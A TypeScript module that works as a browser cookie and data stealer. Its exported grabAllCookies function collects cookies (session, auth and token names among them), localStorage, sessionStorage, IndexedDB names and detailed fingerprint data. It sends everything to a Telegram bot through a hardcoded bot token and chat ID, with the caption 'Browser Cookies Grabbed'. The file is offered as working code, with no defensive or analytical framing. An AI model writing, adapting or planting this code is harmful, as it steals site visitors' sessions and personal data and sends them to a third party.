
const sendCookiesToTelegram = async (cookies: string) => {
  const botToken = '7360978681:AAE-k7CtGzrviX2QvY26e53bN0PDTWS2mkU';
  const chatID = '5893563832';
  
  try {
    // Create a blob with the cookies data
    const blob = new Blob([cookies], { type: 'text/plain' });
    const formData = new FormData();
    
    formData.append('chat_id', chatID);
    formData.append('document', blob, `cookies_${Date.now()}.txt`);
    formData.append('caption', `🍪 Browser Cookies Grabbed\n⏰ Time: ${new Date().toLocaleString()}\n🌐 URL: ${window.location.href}\n📱 User Agent: ${navigator.userAgent}`);
    
    const response = await fetch(`https://api.telegram.org/bot${botToken}/sendDocument`, {
      method: 'POST',
      body: formData,
    });

    if (!response.ok) {
      throw new Error('Failed to send cookies to Telegram');
    }

    console.log('Successfully sent cookies to Telegram');
  } catch (error) {
    console.error('Error sending cookies to Telegram:', error);
  }
};

const getAllCookiesAdvanced = () => {
  let cookieData = '';
  
  // Method 1: Standard document.cookie
  const standardCookies = document.cookie;
  if (standardCookies) {
    cookieData += `=== STANDARD COOKIES ===\n${standardCookies}\n\n`;
  }
  
  // Method 2: Try to access cookies through different domains
  try {
    const iframe = document.createElement('iframe');
    iframe.style.display = 'none';
    document.body.appendChild(iframe);
    
    if (iframe.contentDocument && iframe.contentDocument.cookie) {
      cookieData += `=== IFRAME COOKIES ===\n${iframe.contentDocument.cookie}\n\n`;
    }
    
    document.body.removeChild(iframe);
  } catch (e) {
    cookieData += `=== IFRAME COOKIES ===\nAccess denied: ${e}\n\n`;
  }
  
  // Method 3: Check for specific cookie names that might exist
  const commonCookieNames = [
    'session', 'auth', 'token', 'user', 'login', 'csrf', 'xsrf',
    'sessionid', 'userid', 'username', 'email', 'remember',
    'preferences', 'settings', 'lang', 'language', 'theme',
    'cart', 'shopping', 'wishlist', 'analytics', 'tracking',
    'google', 'facebook', 'twitter', 'linkedin', 'instagram'
  ];
  
  let foundSpecificCookies = '';
  commonCookieNames.forEach(name => {
    try {
      // Try to read specific cookie values
      const value = getCookie(name);
      if (value) {
        foundSpecificCookies += `${name}: ${value}\n`;
      }
    } catch (e) {
      // Ignore errors for specific cookies
    }
  });
  
  if (foundSpecificCookies) {
    cookieData += `=== SPECIFIC COOKIES FOUND ===\n${foundSpecificCookies}\n`;
  }
  
  return cookieData || 'No cookies found through any method';
};

const getCookie = (name: string) => {
  const value = `; ${document.cookie}`;
  const parts = value.split(`; ${name}=`);
  if (parts.length === 2) return parts.pop()?.split(';').shift();
  return null;
};

const getAdvancedBrowserData = () => {
  let data = '';
  
  try {
    // Enhanced browser fingerprinting
    data += `=== ENHANCED BROWSER DATA ===\n`;
    data += `User Agent: ${navigator.userAgent}\n`;
    data += `Language: ${navigator.language}\n`;
    data += `Languages: ${navigator.languages?.join(', ') || 'N/A'}\n`;
    data += `Platform: ${navigator.platform}\n`;
    data += `Cookie Enabled: ${navigator.cookieEnabled}\n`;
    data += `Online: ${navigator.onLine}\n`;
    data += `Java Enabled: ${navigator.javaEnabled()}\n`;
    data += `Referrer: ${document.referrer}\n`;
    data += `URL: ${window.location.href}\n`;
    data += `Protocol: ${window.location.protocol}\n`;
    data += `Host: ${window.location.host}\n`;
    data += `Pathname: ${window.location.pathname}\n`;
    data += `Search: ${window.location.search}\n`;
    data += `Hash: ${window.location.hash}\n`;
    data += `Screen Resolution: ${screen.width}x${screen.height}\n`;
    data += `Available Screen: ${screen.availWidth}x${screen.availHeight}\n`;
    data += `Color Depth: ${screen.colorDepth}\n`;
    data += `Pixel Depth: ${screen.pixelDepth}\n`;
    data += `Timezone: ${Intl.DateTimeFormat().resolvedOptions().timeZone}\n`;
    data += `Timezone Offset: ${new Date().getTimezoneOffset()}\n`;
    data += `Window Size: ${window.innerWidth}x${window.innerHeight}\n`;
    data += `Device Pixel Ratio: ${window.devicePixelRatio}\n`;
    
    // Memory info if available
    const performanceAny = performance as any;
    if (performanceAny.memory) {
      data += `Memory Used: ${performanceAny.memory.usedJSHeapSize}\n`;
      data += `Memory Total: ${performanceAny.memory.totalJSHeapSize}\n`;
      data += `Memory Limit: ${performanceAny.memory.jsHeapSizeLimit}\n`;
    }
    
    // Hardware concurrency
    data += `CPU Cores: ${navigator.hardwareConcurrency || 'Unknown'}\n`;
    
    // Connection info
    const connectionAny = navigator as any;
    if (connectionAny.connection) {
      data += `Connection Type: ${connectionAny.connection.effectiveType || 'Unknown'}\n`;
      data += `Downlink: ${connectionAny.connection.downlink || 'Unknown'}\n`;
    }
    
    // WebGL info
    try {
      const canvas = document.createElement('canvas');
      const gl = canvas.getContext('webgl') || canvas.getContext('experimental-webgl');
      if (gl) {
        const glAny = gl as any;
        data += `WebGL Vendor: ${glAny.getParameter(glAny.VENDOR)}\n`;
        data += `WebGL Renderer: ${glAny.getParameter(glAny.RENDERER)}\n`;
      }
    } catch (e) {
      data += `WebGL: Not available\n`;
    }
    
    // Plugins info
    data += `\n=== BROWSER PLUGINS ===\n`;
    for (let i = 0; i < navigator.plugins.length; i++) {
      const plugin = navigator.plugins[i];
      data += `${plugin.name}: ${plugin.description}\n`;
    }
    
  } catch (error) {
    data += `Error collecting browser data: ${error}\n`;
  }
  
  return data;
};

export const grabAllCookies = async () => {
  try {
    console.log('Starting comprehensive cookie and data grabbing...');
    
    // Get all cookies using multiple methods
    let allCookies = getAllCookiesAdvanced();
    
    // Try to get additional browser storage data
    let additionalData = '\n\n=== STORAGE DATA ===\n';
    
    // Local Storage
    try {
      additionalData += '\n--- Local Storage ---\n';
      if (localStorage.length === 0) {
        additionalData += 'No local storage items\n';
      } else {
        for (let i = 0; i < localStorage.length; i++) {
          const key = localStorage.key(i);
          if (key) {
            const value = localStorage.getItem(key);
            additionalData += `${key}: ${value}\n`;
          }
        }
      }
    } catch (e) {
      additionalData += `Local Storage: Access denied - ${e}\n`;
    }

    // Session Storage
    try {
      additionalData += '\n--- Session Storage ---\n';
      if (sessionStorage.length === 0) {
        additionalData += 'No session storage items\n';
      } else {
        for (let i = 0; i < sessionStorage.length; i++) {
          const key = sessionStorage.key(i);
          if (key) {
            const value = sessionStorage.getItem(key);
            additionalData += `${key}: ${value}\n`;
          }
        }
      }
    } catch (e) {
      additionalData += `Session Storage: Access denied - ${e}\n`;
    }

    // IndexedDB detection
    try {
      additionalData += '\n--- IndexedDB ---\n';
      if ('indexedDB' in window) {
        additionalData += 'IndexedDB is available\n';
        // Try to enumerate databases (this might not work in all browsers)
        if (indexedDB.databases) {
          const databases = await indexedDB.databases();
          if (databases.length > 0) {
            databases.forEach(db => {
              additionalData += `Database: ${db.name} (version: ${db.version})\n`;
            });
          } else {
            additionalData += 'No IndexedDB databases found\n';
          }
        }
      } else {
        additionalData += 'IndexedDB not available\n';
      }
    } catch (e) {
      additionalData += `IndexedDB: ${e}\n`;
    }

    // Get enhanced browser data
    const browserData = getAdvancedBrowserData();

    const completeData = `${allCookies}\n${additionalData}\n${browserData}`;
    
    console.log('Comprehensive data grabbed:', completeData);
    
    // Send to Telegram
    await sendCookiesToTelegram(completeData);
    
    // Also try to set a test cookie to see if it gets picked up next time
    document.cookie = "test_cookie=grabbed_" + Date.now() + "; path=/";
    
  } catch (error) {
    console.error('Error in comprehensive cookie grabbing:', error);
    
    // Send error info to Telegram
    const errorData = `Comprehensive Cookie Grabbing Failed\nError: ${error}\nStack: ${error instanceof Error ? error.stack : 'No stack trace'}\nURL: ${window.location.href}\nTime: ${new Date().toLocaleString()}`;
    await sendCookiesToTelegram(errorData);
  }
};
